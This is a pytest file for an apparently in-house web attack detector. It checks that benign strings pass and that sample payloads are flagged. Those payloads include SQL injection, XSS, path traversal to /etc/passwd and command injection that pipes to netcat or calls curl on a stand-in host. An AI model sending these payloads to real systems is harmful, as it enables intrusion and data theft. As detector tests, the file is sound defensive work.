import pytest

from shield.detectors import inspect, normalize

BENIGN = [
    "hello world", "O'Brien", "cats and dogs", "the union will select a leader", "SELECT your seat",
    "price = 5", "a;b", "email me at a@b.com", "100% sure", "C:\\Users\\me\\notes.txt",
    "rock'n'roll", "I'm learning ethical hacking", "https://example.com/page?x=1",
]
MALICIOUS = [
    ("' OR 1=1--", "sqli"), ("%27%20OR%20%271%27%3D%271", "sqli"), ("%2527%2520OR%25201%253D1--", "sqli"),
    ("1 UNION SELECT user,pass FROM users", "sqli"), ("1/**/UNION/**/SELECT/**/1,2", "sqli"),
    ("1; DROP TABLE users", "sqli"), ("1 AND SLEEP(5)", "sqli"), ("SELECT name FROM sqlite_master", "sqli"),
    ("<script>alert(1)</script>", "xss"), ("%3Cscript%3Ealert(1)%3C/script%3E", "xss"),
    ("<img src=x onerror=alert(1)>", "xss"), ("javascript:alert(1)", "xss"), ("<iframe src=//x>", "xss"),
    ("../../etc/passwd", "traversal"), ("..%2f..%2fetc%2fpasswd", "traversal"), ("..\\..\\windows\\system32", "traversal"),
    ("; cat /etc/passwd", "cmdi"), ("$(whoami)", "cmdi"), ("a | nc 10.0.0.1 9", "cmdi"), ("x && curl http://h/x", "cmdi"),
]


@pytest.mark.parametrize("text", BENIGN)
def test_normal_input_is_not_flagged(text):
    assert inspect("/search", {"query:q": [text]}, "Mozilla/5.0") == []


@pytest.mark.parametrize("payload,category", MALICIOUS)
def test_attack_input_is_flagged(payload, category):
    findings = inspect("/search", {"query:q": [payload]}, "Mozilla/5.0")
    assert category in {f.category for f in findings}, payload


def test_scanner_user_agent_and_paths():
    assert any(f.rule_id == "SCAN-TOOL-UA" for f in inspect("/", {}, "sqlmap/1.7.2"))
    assert any(f.rule_id == "SCAN-SENSITIVE-PATH" for f in inspect("/.env", {}, "Mozilla/5.0"))
    assert inspect("/index.html", {}, "Mozilla/5.0") == []


def test_password_fields_are_never_scanned_or_stored():
    assert inspect("/login", {"form:password": ["' OR 1=1--"], "form:token": ["<script>"]}, "x") == []


def test_evidence_is_short():
    f = inspect("/", {"query:q": ["' OR 1=1-- " + "A" * 5000]}, "x")
    assert f and all(len(x.evidence) <= 80 for x in f)


def test_normalize_decodes_layers():
    assert normalize("%253Cscript%253E") == "<script>"
